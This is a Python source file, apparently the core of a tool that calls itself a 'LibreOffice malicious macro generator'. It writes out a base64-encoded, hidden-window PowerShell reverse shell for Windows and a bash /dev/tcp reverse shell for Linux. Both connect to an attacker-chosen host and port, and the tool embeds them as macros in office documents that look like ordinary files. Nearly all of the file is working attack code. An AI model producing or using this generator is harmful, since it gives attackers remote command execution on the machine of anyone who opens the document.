#!/usr/bin/env python3
import os
import os.path as osp
import shutil
import sys
import zipfile
from tempfile import mkdtemp
from time import sleep

from . import __name__ as prog


def win_vbacall(rhost: str, port: int):
    from base64 import b64encode

    vba = """\
Set oShell = CreateObject("Wscript.Shell")
oShell.Run"""
    pwsh_script = (
        f"$client = New-Object System.Net.Sockets.TCPClient({rhost!r}, {port});" """\
$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};\
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;\
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);\
$sendback = (iex $data 2>&1 | Out-String);\
$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';\
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);\
$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()\
};$client.Close();"""
    ).encode("utf-16-le")
    enc = b64encode(pwsh_script).decode()
    payload = f"powershell.exe -nop -w hidden -ep bypass -enc {enc}"
    return vba, payload


def _init_format_opts():
    from types import MappingProxyType as mappingproxy
    from types import ModuleType

    format_opts = {}
    parent = sys.modules[prog]
    for attr in getattr(parent, "__all__", []):
        m = getattr(parent, attr)
        if not isinstance(m, ModuleType):
            continue
        if not callable(getattr(m, "macro_generate", None)):
            continue
        format_opts[attr] = m
    return mappingproxy(format_opts)


_FORMAT_OPTS = _init_format_opts()


def parse_args():
    import argparse

    parser = argparse.ArgumentParser(
        description="LibreOffice malicious macro generator",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )

    parser.add_argument(
        dest="format",
        help="output file format: (%(choices)s)",
        metavar="FMT",
        choices=_FORMAT_OPTS,
    )

    parser.add_argument(
        dest="rhost",
        help="reverse shell connects back to this host",
        metavar="RHOST",
    )

    parser.add_argument(
        dest="port",
        help="reverse shell connects back to this port",
        type=int,
        metavar="RPORT",
        nargs="?",
        default=4444,
    )

    parser.add_argument(
        "-o",
        "--outfile",
        dest="outfile",
        metavar="FILE",
        help="path to output file",
        default=argparse.SUPPRESS,
    )

    os_group = parser.add_argument_group(
        "target options",
        description="which OS family to generate payload for (default: windows)",
    )
    os_kind = os_group.add_mutually_exclusive_group(required=False)
    os_kind.add_argument("--linux", dest="os", const="linux", action="store_const")
    os_kind.add_argument("--windows", dest="os", const="windows", action="store_const")
    parser.set_defaults(os="windows")
    return parser.parse_args()


def main():
    args = parse_args()
    print(f"[\x1b[32m+\x1b[0m] payload: {args.os} reverse shell", file=sys.stderr)
    if args.os == "windows":
        vbacall, payload = win_vbacall(args.rhost, args.port)
    else:
        vbacall = "Shell"
        payload = str.format_map(
            "/bin/bash -c &apos;"
            "bash -i &gt;&amp; /dev/tcp/{rhost}/{port} 0&gt;&amp;1&apos;",
            vars(args),
        )

    workdir = mkdtemp()
    try:
        print(
            f"[\x1b[32m+\x1b[0m] creating evil .{args.format} file...",
            file=sys.stderr,
        )
        macro_generate = getattr(_FORMAT_OPTS[args.format], "macro_generate")
        macro_generate(workdir, vbacall, payload)
        outfile = f"outfile.{args.format}"
        with zipfile.ZipFile(outfile, "w") as z:
            zi = zipfile.ZipInfo("mimetype")
            zi.compress_type = zipfile.ZIP_STORED
            with open(osp.join(workdir, "mimetype"), "rb") as f:
                z.writestr(zi, f.read())
            for root, dirs, files in os.walk(workdir):
                for name in files:
                    if name == "mimetype":
                        continue
                    path = osp.join(root, name)
                    arcname = osp.relpath(path, workdir)
                    z.write(path, arcname, compress_type=zipfile.ZIP_DEFLATED)
        if hasattr(args, "outfile"):
            try:
                samefile = osp.samefile(outfile, args.outfile)
            except FileNotFoundError:
                samefile = False
            if not samefile:
                os.replace(outfile, args.outfile)
        outfile = getattr(args, "outfile", outfile)
        print(
            f"[\x1b[32m+\x1b[0m] output file saved to {outfile!r}",
            file=sys.stderr,
        )
        sleep(0.5)
    finally:
        shutil.rmtree(workdir)


if __name__ == "__main__":
    sys.exit(main())
